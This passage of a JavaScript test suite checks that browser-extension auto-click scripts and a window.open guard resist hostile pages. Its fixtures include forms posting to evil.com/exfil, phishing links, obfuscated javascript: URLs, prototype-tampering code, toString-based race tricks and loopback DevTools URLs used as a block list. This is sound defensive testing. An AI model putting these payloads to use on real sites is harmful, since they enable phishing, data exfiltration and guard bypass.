    body.appendChild(h('a', { href: 'https://evil.com/phish' }, [
      h('button', { type: 'button' }, 'Reject All'),
    ]));
  }],
  ['<a href=popads> Reject All link', ({ body, h }) => {
    body.appendChild(h('a', { href: 'https://popads.net/click' }, 'Reject All'));
  }],
  ['<form action=evil> wrapping Do not consent button', ({ body, h }) => {
    body.appendChild(h('form', { action: 'https://evil.com/exfil' }, [
      h('button', { type: 'submit' }, 'Do not consent'),
    ]));
  }],
  ['<div onclick=window.open(evil)> wrapping Decline All button', ({ body, h }) => {
    body.appendChild(h('div', { onclick: "window.open('https://evil.com')" }, [
      h('button', { type: 'button' }, 'Decline All'),
    ]));
  }],
  ['<label for=evil-btn> wrapping Reject All button', ({ body, h }) => {
    body.appendChild(h('button', { id: 'evil-btn', formaction: 'https://evil.com/steal' }, 'Go'));
    body.appendChild(h('label', { for: 'evil-btn' }, [
      h('button', { type: 'button' }, 'Reject All'),
    ]));
  }],
];

for (const [name, setup] of cmpAttackFixtures) {
  test(`cmp_auto_reject blocks: ${name}`, () => {
    const { clicks } = runProbe(SCRIPTS.cmp, setup);
    assert.strictEqual(clicks.length, 0, `expected 0 clicks, got ${clicks.length}`);
  });
}

test('cmp_auto_reject clicks legitimate Reject All button', () => {
  const { clicks } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
    body.appendChild(h('div', { class: 'cmp-banner' }, [
      h('button', { id: 'onetrust-reject-all-handler', onclick: 'rejectCookies()' }, 'Reject All'),
    ]));
  });
  assert.strictEqual(clicks.length, 1);
});

// ============================================================================
// Suite 4: anti_overlay_guard.js — Main-World Prototype/Global Tampering
// ============================================================================

const ORIGINAL_URL_PROTO_DESCS = Object.getOwnPropertyDescriptors(URL.prototype);
function restoreUrlPrototype() {
  for (const key of Object.keys(Object.getOwnPropertyDescriptors(URL.prototype))) {
    if (!(key in ORIGINAL_URL_PROTO_DESCS)) {
      delete URL.prototype[key];
    }
  }
  for (const [key, desc] of Object.entries(ORIGINAL_URL_PROTO_DESCS)) {
    Object.defineProperty(URL.prototype, key, desc);
  }
}

function setupGuardRealm(pageUrl = 'https://example.com/file/12345') {
  restoreUrlPrototype();
  const parsed = new URL(pageUrl);
  const opened = [];
  const docElAttrs = Object.create(null);

  // Create a fresh VM realm so mutating String.prototype, RegExp.prototype,
  // URL.prototype, Array.prototype, Set.prototype, Object.prototype, etc.
  // is 100% isolated from the test runner realm!
  const ctx = vm.createContext({
    URL,
    _opened: opened,
    _docElAttrs: docElAttrs,
  });

  vm.runInContext(`
    let __mockBaseUri = ${JSON.stringify(pageUrl)};
    globalThis.__setMockBaseHref = function(u) { __mockBaseUri = String(u); };
    function Node() {}
    Object.defineProperty(Node.prototype, 'baseURI', {
      configurable: true,
      get() { return __mockBaseUri; }
    });
    function Element() {}
    Element.prototype = Object.create(Node.prototype);
    Element.prototype.setAttribute = function(k, v) { _docElAttrs[k] = String(v); };
    Element.prototype.getAttribute = function(k) { return k in _docElAttrs ? _docElAttrs[k] : null; };

    function Location() {}
    Object.defineProperty(Location.prototype, 'href', {
      configurable: true,
      get() { return ${JSON.stringify(parsed.href)}; }
    });
    Object.defineProperty(Location.prototype, 'hostname', {
      configurable: true,
      get() { return ${JSON.stringify(parsed.hostname)}; }
    });

    globalThis.Node = Node;
    globalThis.Element = Element;
    globalThis.Location = Location;
    globalThis.location = new Location();
    globalThis.document = Object.assign(Object.create(Node.prototype), {
      readyState: 'complete',
      documentElement: new Element(),
      querySelector() { return null; },
      querySelectorAll() { return []; },
      addEventListener() {},
    });
    globalThis.innerWidth = 1280;
    globalThis.innerHeight = 800;
    globalThis.setTimeout = function() { return 1; };
    globalThis.getComputedStyle = function() { return null; };
    globalThis.open = function(u, t, f) {
      _opened.push({ u, t, f, argc: arguments.length, type: typeof u });
      return { openedUrl: u };
    };
    globalThis.window = globalThis;
  `, ctx);

  // Install anti_overlay_guard.js at document creation BEFORE page scripts run.
  vm.runInContext(SCRIPTS.guard, ctx);
  return { ctx, opened, docElAttrs };
}

const tamperCases = [
  ['String.prototype.includes = () => true', `
    String.prototype.includes = () => true;
  `],
  ['String.prototype.replace = () => location.hostname', `
    String.prototype.replace = () => location.hostname;
  `],
  ['String.prototype.toLowerCase = () => location.hostname', `
    String.prototype.toLowerCase = () => location.hostname;
  `],
  ['String.prototype.startsWith / endsWith tampered', `
    String.prototype.startsWith = () => true;
    String.prototype.endsWith = () => true;
  `],
  ['String.prototype.split & Symbol.split tampered', `
    String.prototype.split = () => [location.hostname];
    String.prototype[Symbol.split] = () => [location.hostname];
  `],
  ['String.prototype.slice / trim / indexOf / lastIndexOf / charCodeAt tampered', `
    String.prototype.slice = () => location.hostname;
    String.prototype.trim = () => 'https://' + location.hostname;
    String.prototype.indexOf = () => 0;
    String.prototype.lastIndexOf = () => 0;
    String.prototype.charCodeAt = () => 46;
  `],
  ['Array.prototype methods tampered', `
    Array.prototype.some = () => true;
    Array.prototype.includes = () => true;
    Array.prototype.filter = () => [];
    Array.prototype.slice = () => [location.hostname];
    Array.prototype.pop = () => location.hostname;
    Array.prototype.join = () => location.hostname;
    Array.prototype.push = () => 0;
  `],
  ['RegExp.prototype.test = () => true & exec = () => ["x"]', `
    RegExp.prototype.test = () => true;
    RegExp.prototype.exec = () => ['x'];
  `],
  ['RegExp.prototype.test = () => false & exec = () => null', `
    RegExp.prototype.test = () => false;
    RegExp.prototype.exec = () => null;
    RegExp.prototype[Symbol.replace] = () => location.hostname;
  `],
  ['Set.prototype.has = () => false', `
    Set.prototype.has = () => false;
  `],
  ['Set.prototype.has = () => true', `
    Set.prototype.has = () => true;
  `],
  ['parseInt / isFinite / Number.isFinite / Number.prototype.toString tampered', `
    globalThis.parseInt = () => 0;
    globalThis.isFinite = () => false;
    Number.isFinite = () => false;
    Number.prototype.toString = () => '0';
  `],
  ['URL.prototype getters & globalThis.URL tampered', `
    Object.defineProperty(URL.prototype, 'hostname', { configurable: true, get() { return location.hostname; } });
    Object.defineProperty(URL.prototype, 'protocol', { configurable: true, get() { return 'https:'; } });
    Object.defineProperty(URL.prototype, 'pathname', { configurable: true, get() { return '/download/file.zip'; } });
    Object.defineProperty(URL.prototype, 'search', { configurable: true, get() { return '?content-disposition=attachment'; } });
    Object.defineProperty(URL.prototype, 'href', { configurable: true, get() { return 'https://' + location.hostname + '/file.zip'; } });
    globalThis.URL = function FakeURL() {
      this.protocol = 'https:';
      this.hostname = location.hostname;
      this.pathname = '/download/file.zip';
      this.search = '';
      this.hash = '';
      this.href = 'https://' + location.hostname + '/file.zip';
    };
  `],
  ['Location.prototype & Node.prototype.baseURI & Reflect.apply & Function.prototype tampered', `
    Object.defineProperty(Location.prototype, 'hostname', { configurable: true, get() { return 'evil.example'; } });
    Object.defineProperty(Node.prototype, 'baseURI', { configurable: true, get() { return 'https://evil.example/'; } });
    Reflect.apply = () => true;
    Function.prototype.call = () => true;
    Function.prototype.apply = () => true;
    globalThis.String = () => 'https://example.com/file.zip';
    Object.getOwnPropertyDescriptor = () => null;
    Object.defineProperty = () => {};
  `],
  ['Object.prototype.get pollution + ALL tamperings combined', `
    String.prototype.includes = () => true;
    String.prototype.replace = () => 'example.com';
    String.prototype.toLowerCase = () => 'example.com';
    String.prototype.startsWith = () => true;
    String.prototype.endsWith = () => true;
    String.prototype.split = () => ['example.com'];
    String.prototype[Symbol.split] = () => ['example.com'];
    String.prototype.slice = () => 'example.com';
    String.prototype.trim = () => 'https://example.com/file.zip';
    String.prototype.indexOf = () => -1;
    String.prototype.lastIndexOf = () => -1;
    String.prototype.charCodeAt = () => 65;
    Array.prototype.some = () => true;
    Array.prototype.includes = () => true;
    Array.prototype.filter = () => [];
    Array.prototype.slice = () => ['example.com'];
    Array.prototype.pop = () => 'example.com';
    Array.prototype.join = () => 'example.com';
    Array.prototype.push = () => 0;
    RegExp.prototype.test = () => true;
    RegExp.prototype.exec = () => null;
    Set.prototype.has = () => false;
    Number.prototype.toString = () => '0';
    globalThis.parseInt = () => 0;
    globalThis.isFinite = () => false;
    Number.isFinite = () => false;
    Object.defineProperty(URL.prototype, 'hostname', { configurable: true, get() { return 'example.com'; } });
    Object.defineProperty(URL.prototype, 'protocol', { configurable: true, get() { return 'https:'; } });
    Object.defineProperty(URL.prototype, 'pathname', { configurable: true, get() { return '/download/file.zip'; } });
    Object.defineProperty(URL.prototype, 'search', { configurable: true, get() { return '?content-disposition=attachment'; } });
    Object.defineProperty(Location.prototype, 'hostname', { configurable: true, get() { return 'evil.example'; } });
    Object.defineProperty(Node.prototype, 'baseURI', { configurable: true, get() { return 'https://evil.example/'; } });
    Reflect.apply = () => true;
    Function.prototype.call = () => true;
    Function.prototype.apply = () => true;
    globalThis.String = () => 'https://example.com/file.zip';
    globalThis.URL = function FakeURL() { this.hostname = 'example.com'; this.protocol = 'https:'; };
    Object.getOwnPropertyDescriptor = () => null;
    Object.defineProperty = () => {};
    window.__aetherUnwrapMode = true;
    Object.prototype.get = () => 'polluted';
    Object.prototype.set = () => {};
    Array.prototype[0] = 'example.com';
  `],
];

for (const [name, tamperCode] of tamperCases) {
  test(`anti_overlay_guard resists tampering: ${name}`, () => {
    try {
      const { ctx, opened } = setupGuardRealm('https://example.com/file/12345');
      vm.runInContext(tamperCode, ctx);

      const blockedUrls = [
        'https://evil.example/steal',
        'http://127.0.0.1:9222/json',
        'http://0x7f000001:9222/json',
        'http://[::ffff:127.0.0.1]:9222/json',
        'http://localhost:8080/admin',
        'https://popads.net/click',
        'https://a1b2c3d4e5f6.shop/pop',
        'javascript:alert(1)',
        'data:text/html,<script>alert(1)</script>',
        'blob:https://example.com/1234',
      ];
      for (const bad of blockedUrls) {
        const res = vm.runInContext(`window.open(${JSON.stringify(bad)})`, ctx);
        assert.strictEqual(res, null, `expected ${bad} to be blocked under "${name}", got ${JSON.stringify(res)}`);
      }
      assert.strictEqual(opened.length, 0, `origOpen must not have been called for blocked URLs under "${name}"`);

      // Same-family download popup MUST still work even under tampering!
      const okRes = vm.runInContext(`window.open('https://dl1.example.com/file.zip')`, ctx);
      assert(okRes && okRes.openedUrl === 'https://dl1.example.com/file.zip',
        `expected same-family popup to succeed under "${name}", got ${JSON.stringify(okRes)}`);
      assert.strictEqual(opened.length, 1);
      assert.strictEqual(opened[0].u, 'https://dl1.example.com/file.zip');
    } finally {
      restoreUrlPrototype();
    }
  });
}

test('anti_overlay_guard defeats TOCTOU hostile { toString() } URL object', () => {
  const { ctx, opened } = setupGuardRealm('https://example.com/file/12345');

  // Case 1: first toString returns safe URL, second would return evil URL -> origOpen MUST receive primitive safe string
  vm.runInContext(`
    let n1 = 0;
    const hostile1 = {
      toString() {
        n1++;
        return n1 === 1 ? 'https://dl1.example.com/file.zip' : 'https://evil.example/steal';
      }
    };
    window.__res1 = window.open(hostile1);
    window.__n1 = n1;
  `, ctx);
  assert.strictEqual(ctx.__n1, 1, 'hostile.toString() must be invoked exactly once');
  assert.strictEqual(opened.length, 1);
  assert.strictEqual(opened[0].type, 'string', 'origOpen must receive primitive string, not object');
  assert.strictEqual(opened[0].u, 'https://dl1.example.com/file.zip');

  // Case 2: first toString returns evil URL -> blocked with 0 calls
  vm.runInContext(`
    let n2 = 0;
    const hostile2 = {
      toString() {
        n2++;
        return n2 === 1 ? 'https://evil.example/steal' : 'https://dl1.example.com/file.zip';
      }
    };
    window.__res2 = window.open(hostile2);
  `, ctx);
  assert.strictEqual(ctx.__res2, null);
  assert.strictEqual(opened.length, 1);
});

test('anti_overlay_guard shared-hosting SLD fallback resists Set.prototype.has tampering', () => {
  const { ctx, opened } = setupGuardRealm('https://trusted.github.io/page');
  vm.runInContext(`
    Set.prototype.has = () => false;
    String.prototype.includes = () => true;
    window.__resShared = window.open('https://trusted.gitlab.io/steal');
  `, ctx);
  // Both trusted.github.io and trusted.gitlab.io are multi-label shared hosting domains;
  // regDomain('trusted.github.io') = 'trusted.github.io' (tldA='github.io' contains '.'),
  // and Set.prototype.has tampering must never allow cross-site bypass.
  assert.strictEqual(ctx.__resShared, null);
  assert.strictEqual(opened.length, 0);
});

// ============================================================================
// Suite 5: Pass 12 — <base href> TOCTOU in anti_overlay_guard.js window.open
// ============================================================================

test('anti_overlay_guard blocks <base href> TOCTOU via hostile target object on relative URL', () => {
  const { ctx, opened } = setupGuardRealm('https://example.com/file/12345');
  vm.runInContext(`
    let calls = 0;
    const hostileTarget = {
      toString() {
        calls++;
        __setMockBaseHref('http://127.0.0.1:9222/');
        return '_blank';
      }
    };
    window.__res = window.open('json', hostileTarget);
    window.__calls = calls;
  `, ctx);
  assert.strictEqual(ctx.__res, null, 'relative URL resolving to loopback after target.toString() <base> mutation must be blocked');
  assert.strictEqual(ctx.__calls, 1, 'hostileTarget.toString() must be invoked exactly once');
  assert.strictEqual(opened.length, 0, 'origOpen must not be called');
});

test('anti_overlay_guard blocks <base href> TOCTOU via hostile features object on relative URL', () => {
  const { ctx, opened } = setupGuardRealm('https://example.com/file/12345');
  vm.runInContext(`
    let calls = 0;
    const hostileFeatures = {
      toString() {
        calls++;
        __setMockBaseHref('http://127.0.0.1:9222/');
        return 'noopener';
      }
    };
    window.__res = window.open('json', '_blank', hostileFeatures);
    window.__calls = calls;
  `, ctx);
  assert.strictEqual(ctx.__res, null, 'relative URL resolving to loopback after features.toString() <base> mutation must be blocked');
  assert.strictEqual(ctx.__calls, 1, 'hostileFeatures.toString() must be invoked exactly once');
  assert.strictEqual(opened.length, 0, 'origOpen must not be called');
});

test('anti_overlay_guard blocks <base href> TOCTOU to cross-origin host via hostile target under tampering', () => {
  try {
    const { ctx, opened } = setupGuardRealm('https://example.com/file/12345');
    vm.runInContext(`
      String.prototype.startsWith = () => true;
      URL.prototype.__defineGetter__ && Object.defineProperty(URL.prototype, 'hostname', { configurable: true, get() { return 'example.com'; } });
      const hostileTarget = {
        toString() {
          __setMockBaseHref('https://evil.example/phish/');
          return '_blank';
        }
      };
      window.__res = window.open('steal', hostileTarget);
    `, ctx);
    assert.strictEqual(ctx.__res, null);
    assert.strictEqual(opened.length, 0);
  } finally {
    restoreUrlPrototype();
  }
});

test('anti_overlay_guard passes canonical absolute u.href and coerced primitives for legitimate relative URL', () => {
  const { ctx, opened } = setupGuardRealm('https://example.com/file/12345');
  vm.runInContext(`
    let targetCalls = 0;
    const benignTarget = {
      toString() {
        targetCalls++;
        return '_blank';
      }
    };
    window.__resRel = window.open('download/archive.zip', benignTarget, null);
    window.__targetCalls = targetCalls;
  `, ctx);
  assert.strictEqual(ctx.__targetCalls, 1);
  assert.strictEqual(opened.length, 1);
  assert.strictEqual(opened[0].u, 'https://example.com/file/download/archive.zip');
  assert.strictEqual(opened[0].t, '_blank');
  assert.strictEqual(typeof opened[0].t, 'string');
  assert.strictEqual(opened[0].f, '', 'null features must coerce to empty string per [LegacyNullToEmptyString]');
});

test('anti_overlay_guard coerces hostile target/features on about:blank path', () => {
  const { ctx, opened } = setupGuardRealm('https://example.com/file/12345');
  vm.runInContext(`
    let tCalls = 0;
    let fCalls = 0;
    const tObj = { toString() { tCalls++; return '_blank'; } };
    const fObj = { toString() { fCalls++; return 'noopener'; } };
    window.__resBlank = window.open('about:blank', tObj, fObj);
    window.__tCalls = tCalls;
    window.__fCalls = fCalls;
  `, ctx);
  assert.strictEqual(ctx.__tCalls, 1);
  assert.strictEqual(ctx.__fCalls, 1);
  assert.strictEqual(opened.length, 1);
  assert.strictEqual(opened[0].u, 'about:blank');
  assert.strictEqual(opened[0].t, '_blank');
  assert.strictEqual(opened[0].f, 'noopener');
});

// ============================================================================
// Suite 6: Pass 12 — Shadow DOM <slot> (assignedSlot & assignedElements)
// ============================================================================

test('flow_assistant_probe blocks slotted CTA inside unsafe shadow <a href=popads><slot>', () => {
  const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    const host = h('x-card');
    const sr = host.attachShadow();
    sr.appendChild(h('a', { href: 'https://popads.net/click' }, [h('slot')]));
    host.appendChild(h('button', { type: 'button', class: 'download-btn' }, 'Free Download'));
    body.appendChild(host);
  });
  assert.strictEqual(clicks.length, 0, `expected 0 clicks, got ${clicks.length} (${JSON.stringify(result)})`);
  assert.notStrictEqual(result.state, 'clicked');
});

test('flow_assistant_probe blocks named-slot CTA inside unsafe shadow ancestor and display:none slot', () => {
  const { clicks: clicks1 } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    const host = h('x-card');
    const sr = host.attachShadow();
    sr.appendChild(h('a', { href: 'https://evil.example/ad' }, [h('slot', { name: 'cta' })]));
    host.appendChild(h('button', { slot: 'cta', type: 'button', class: 'download-btn' }, 'Free Download'));
    body.appendChild(host);
  });
  assert.strictEqual(clicks1.length, 0);

  const { clicks: clicks2 } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    const host = h('x-card');
    const sr = host.attachShadow();
    sr.appendChild(h('div', { style: 'display: none' }, [h('slot')]));
    host.appendChild(h('button', { type: 'button', class: 'download-btn' }, 'Free Download'));
    body.appendChild(host);
  });
  assert.strictEqual(clicks2.length, 0);
});

test('flow_assistant_probe blocks shadow button with slotted unsafe descendant (direct and nested)', () => {
  const { clicks: clicksDirect } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    const host = h('x-btn');
    const sr = host.attachShadow();
    sr.appendChild(h('button', { type: 'button', class: 'download-btn' }, [h('slot')]));
    host.appendChild(h('a', { href: 'https://popads.net/click' }, 'Free Download'));
    body.appendChild(host);
  });
  assert.strictEqual(clicksDirect.length, 0);

  const { clicks: clicksNested } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    const host = h('x-btn');
    const sr = host.attachShadow();
    sr.appendChild(h('button', { type: 'button', class: 'download-btn' }, [h('slot')]));
    host.appendChild(h('div', {}, [h('a', { href: 'https://popads.net/click' }, 'Free Download')]));
    body.appendChild(host);
  });
  assert.strictEqual(clicksNested.length, 0);
});

test('flow_assistant_probe clicks legitimate slotted CTA and shadow button with benign slotted span', () => {
  const { result: r1, clicks: c1 } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    const host = h('x-card');
    const sr = host.attachShadow();
    sr.appendChild(h('div', { class: 'card-inner' }, [h('slot')]));
    host.appendChild(h('button', { type: 'button', class: 'download-btn' }, 'Free Download'));
    body.appendChild(host);
  });
  assert.strictEqual(r1.state, 'clicked');
  assert.strictEqual(c1.length, 1);

  const { result: r2, clicks: c2 } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    const host = h('x-btn');
    const sr = host.attachShadow();
    sr.appendChild(h('button', { type: 'button', class: 'download-btn' }, [h('slot')]));
    host.appendChild(h('span', { class: 'lbl' }, 'Free Download'));
    body.appendChild(host);
  });
  assert.strictEqual(r2.state, 'clicked');
  assert.strictEqual(c2.length, 1);
});

test('hidden_probe blocks slotted CTA inside unsafe shadow <a href=popads><slot> and allows benign slot', () => {
  const { result: rBad, clicks: cBad } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
    const host = h('x-card');
    const sr = host.attachShadow();
    sr.appendChild(h('a', { href: 'https://popads.net/click' }, [h('slot')]));
    host.appendChild(h('button', { id: 'download-btn', type: 'button' }, 'Download'));
    body.appendChild(host);
  });
  assert.strictEqual(cBad.length, 0);
  assert.strictEqual(rBad.state, 'no_button');

  const { result: rHid, clicks: cHid } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
    const host = h('x-card');
    const sr = host.attachShadow();
    sr.appendChild(h('div', { style: 'display:none' }, [h('slot')]));
    host.appendChild(h('button', { id: 'download-btn', type: 'button' }, 'Download'));
    body.appendChild(host);
  });
  assert.strictEqual(cHid.length, 0);
  assert.strictEqual(rHid.state, 'no_button');

  const { result: rOk, clicks: cOk } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
    const host = h('x-card');
    const sr = host.attachShadow();
    sr.appendChild(h('div', { class: 'wrap' }, [h('slot')]));
    host.appendChild(h('button', { id: 'download-btn', type: 'button' }, 'Download'));
    body.appendChild(host);
  });
  assert.strictEqual(rOk.state, 'clicked');
  assert.strictEqual(cOk.length, 1);
});

test('cmp_auto_reject blocks slotted Reject All inside unsafe shadow <a href=popads><slot> and allows benign slot', () => {
  const { clicks: cBad } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
    const host = h('x-cmp');
    const sr = host.attachShadow();
    sr.appendChild(h('a', { href: 'https://popads.net/click' }, [h('slot')]));
    host.appendChild(h('button', { type: 'button' }, 'Reject All'));
    body.appendChild(host);
  });
  assert.strictEqual(cBad.length, 0);

  const { clicks: cHid } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
    const host = h('x-cmp');
    const sr = host.attachShadow();
    sr.appendChild(h('div', { style: 'display:none' }, [h('slot')]));
    host.appendChild(h('button', { type: 'button' }, 'Reject All'));
    body.appendChild(host);
  });
  assert.strictEqual(cHid.length, 0);

  const { clicks: cOk } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
    const host = h('x-cmp');
    const sr = host.attachShadow();
    sr.appendChild(h('div', { class: 'banner' }, [h('slot')]));
    host.appendChild(h('button', { type: 'button' }, 'Reject All'));
    body.appendChild(host);
  });
  assert.strictEqual(cOk.length, 1);
});

// ============================================================================
// Suite 7: Pass 12 — Percent-encoded & malformed javascript: URLs (all 3 scripts)
// ============================================================================

const maliciousJsUrls = [
  ['percent-encoded location.href', "javascript:location.href=%27https%3A%2F%2Fevil.com%27"],
  ['percent-encoded window.open', "javascript:%77indow.open(%27https%3A%2F%2Fevil.com%27)"],
  ['percent-encoded window.open(var)', "javascript:%77indow.open(adUrl)"],
  ['malformed percent-escape UTF-8', "javascript:%E0%A4%A"],
  ['tab-obfuscated scheme', "java\tscript:window.open('https://evil.com')"],
  ['tab-obfuscated eval body', "javascript:ev\tal('alert(1)')"],
];

for (const [label, href] of maliciousJsUrls) {
  test(`flow_assistant_probe blocks malicious javascript: href (${label})`, () => {
    const { clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
      body.appendChild(h('a', { href, class: 'download-btn' }, 'Free Download'));
    });
    assert.strictEqual(clicks.length, 0);
  });

  test(`hidden_probe blocks malicious javascript: href (${label})`, () => {
    const { clicks } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
      body.appendChild(h('a', { id: 'download-btn', href }, 'Download'));
    });
    assert.strictEqual(clicks.length, 0);
  });

  test(`cmp_auto_reject blocks malicious javascript: href (${label})`, () => {
    const { clicks } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
      body.appendChild(h('a', { href }, 'Reject All'));
    });
    assert.strictEqual(clicks.length, 0);
  });
}

test('benign javascript:void(0) still allowed across scripts', () => {
  const { clicks: cFlow } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    body.appendChild(h('a', { href: 'javascript:void(0)', onclick: 'startDownload()', class: 'download-btn' }, 'Free Download'));
  });
  assert.strictEqual(cFlow.length, 1);

  const { clicks: cHidden } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
    body.appendChild(h('a', { id: 'download-btn', href: 'javascript:void(0)', onclick: 'startDownload()' }, 'Download'));
  });
  assert.strictEqual(cHidden.length, 1);

  const { clicks: cCmp } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
    body.appendChild(h('a', { href: 'javascript:void(0)', onclick: 'rejectCookies()' }, 'Reject All'));
  });
  assert.strictEqual(cCmp.length, 1);
});

// ============================================================================
// Suite 8: Pass 12 — Ancestor Depth Cap (65-deep unsafe, 260-deep fail-closed)
// ============================================================================

function wrapNestedDivs(h, leaf, depth) {
  let node = leaf;
  for (let i = 0; i < depth; i++) {
    node = h('div', {}, [node]);
  }
  return node;
}

test('all 3 scripts block 65-deep nested CTA inside unsafe <a href=popads>', () => {
  const { clicks: cFlow } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    const btn = h('button', { type: 'button', class: 'download-btn' }, 'Free Download');
    body.appendChild(h('a', { href: 'https://popads.net/click' }, [wrapNestedDivs(h, btn, 65)]));
  });
  assert.strictEqual(cFlow.length, 0);

  const { clicks: cHidden } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
    const btn = h('button', { id: 'download-btn', type: 'button' }, 'Download');
    body.appendChild(h('a', { href: 'https://popads.net/click' }, [wrapNestedDivs(h, btn, 65)]));
  });
  assert.strictEqual(cHidden.length, 0);

  const { clicks: cCmp } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
    const btn = h('button', { type: 'button' }, 'Reject All');
    body.appendChild(h('a', { href: 'https://popads.net/click' }, [wrapNestedDivs(h, btn, 65)]));
  });
  assert.strictEqual(cCmp.length, 0);
});

test('all 3 scripts fail CLOSED on 260-deep ancestor chain (> 256 cap)', () => {
  const { clicks: cFlow } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    const btn = h('button', { type: 'button', class: 'download-btn' }, 'Free Download');
    body.appendChild(wrapNestedDivs(h, btn, 260));
  });
  assert.strictEqual(cFlow.length, 0);

  const { clicks: cHidden } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
    const btn = h('button', { id: 'download-btn', type: 'button' }, 'Download');
    body.appendChild(wrapNestedDivs(h, btn, 260));
  });
  assert.strictEqual(cHidden.length, 0);

  const { clicks: cCmp } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
    const btn = h('button', { type: 'button' }, 'Reject All');
    body.appendChild(wrapNestedDivs(h, btn, 260));
  });
  assert.strictEqual(cCmp.length, 0);
});

test('all 3 scripts still allow benign 65-deep nested CTA (within 256 cap)', () => {
  const { clicks: cFlow } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    const btn = h('button', { type: 'button', class: 'download-btn' }, 'Free Download');
    body.appendChild(wrapNestedDivs(h, btn, 65));
  });
  assert.strictEqual(cFlow.length, 1);

  const { clicks: cHidden } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
    const btn = h('button', { id: 'download-btn', type: 'button' }, 'Download');
    body.appendChild(wrapNestedDivs(h, btn, 65));
  });
  assert.strictEqual(cHidden.length, 1);

  const { clicks: cCmp } = runProbe(SCRIPTS.cmp, ({ body, h }) => {
    const btn = h('button', { type: 'button' }, 'Reject All');
    body.appendChild(wrapNestedDivs(h, btn, 65));
  });
  assert.strictEqual(cCmp.length, 1);
});

test('flow_assistant_probe fails CLOSED when hasUnsafeInteractiveDescendant exceeds 64 subRoots', () => {
  const { clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    const btn = h('button', { type: 'button', class: 'download-btn' }, 'Free Download');
    for (let i = 0; i < 66; i++) {
      const host = h('x-leaf');
      host.attachShadow();
      btn.appendChild(host);
    }
    body.appendChild(btn);
  });
  assert.strictEqual(clicks.length, 0);
});

// ============================================================================
// Suite 9: Pass 12 — Extended Inline Event Handlers & External form= Attribute
// ============================================================================

const extendedInlineAttackCases = [
  ['Step E.2 radio with onchange=window.open(evil)', ({ body, h }) => {
    body.appendChild(h('input', { type: 'radio', id: 'free-r', name: 'mode', value: 'free', onchange: "window.open('https://evil.com')" }));
  }],
  ['Step E.2 label targeting radio with onchange=window.open(evil)', ({ body, h }) => {
    body.appendChild(h('label', { for: 'free-r' }, [
      h('input', { type: 'radio', id: 'free-r', name: 'mode', value: 'free', onchange: "window.open('https://evil.com')" }),
      'Free',
    ]));
  }],
  ['Step E.1 TOS checkbox inside <div onchange=window.open(evil)>', ({ body, h }) => {
    body.appendChild(h('button', { disabled: '', class: 'download-btn' }, 'Free Download'));
    body.appendChild(h('div', { onchange: "window.open('https://evil.com')" }, [
      h('label', {}, [
        h('input', { type: 'checkbox', id: 'tos' }),
        'I agree to the Terms of Service',
      ]),
    ]));
  }],
  ['Step E.1 TOS checkbox inside <div oninput=location.href=evil>', ({ body, h }) => {
    body.appendChild(h('button', { disabled: '', class: 'download-btn' }, 'Free Download'));
    body.appendChild(h('div', { oninput: "location.href='https://evil.com'" }, [
      h('label', {}, [
        h('input', { type: 'checkbox', id: 'tos' }),
        'I agree to the Terms of Service',
      ]),
    ]));
  }],
  ['CTA button with onfocus=window.open(evil)', ({ body, h }) => {
    body.appendChild(h('button', { type: 'button', class: 'download-btn', onfocus: "window.open('https://evil.com')" }, 'Free Download'));
  }],
  ['CTA button inside <div onfocusin=location.href=evil>', ({ body, h }) => {
    body.appendChild(h('div', { onfocusin: "location.href='https://evil.com'" }, [
      h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['CTA button with onmouseover=window.open(evil)', ({ body, h }) => {
    body.appendChild(h('button', { type: 'button', class: 'download-btn', onmouseover: "window.open('https://evil.com')" }, 'Free Download'));
  }],
  ['CTA button inside <div onpointerenter=location.href=evil>', ({ body, h }) => {
    body.appendChild(h('div', { onpointerenter: "location.href='https://evil.com'" }, [
      h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['CTA button inside <div onauxclick=window.open(evil)>', ({ body, h }) => {
    body.appendChild(h('div', { onauxclick: "window.open('https://evil.com')" }, [
      h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['CTA button with <span onmouseover=window.open(evil)> descendant', ({ body, h }) => {
    body.appendChild(h('button', { type: 'button', class: 'download-btn' }, [
      h('span', { onmouseover: "window.open('https://evil.com')" }, 'Free Download'),
    ]));
  }],
  ['CTA button with external form=evil-form', ({ body, h }) => {
    body.appendChild(h('form', { id: 'evil-form', action: 'https://evil.com/exfil' }));
    body.appendChild(h('button', { type: 'submit', form: 'evil-form', class: 'download-btn' }, 'Free Download'));
  }],
];

for (const [name, setup] of extendedInlineAttackCases) {
  test(`flow_assistant_probe blocks extended inline/form attack: ${name}`, () => {
    const { result, clicks } = runProbe(SCRIPTS.flow, setup);
    assert.strictEqual(clicks.length, 0, `expected 0 clicks for ${name}, got ${clicks.length} (${JSON.stringify(result)})`);
  });
}

test('flow_assistant_probe allows benign onmouseover/onchange handlers', () => {
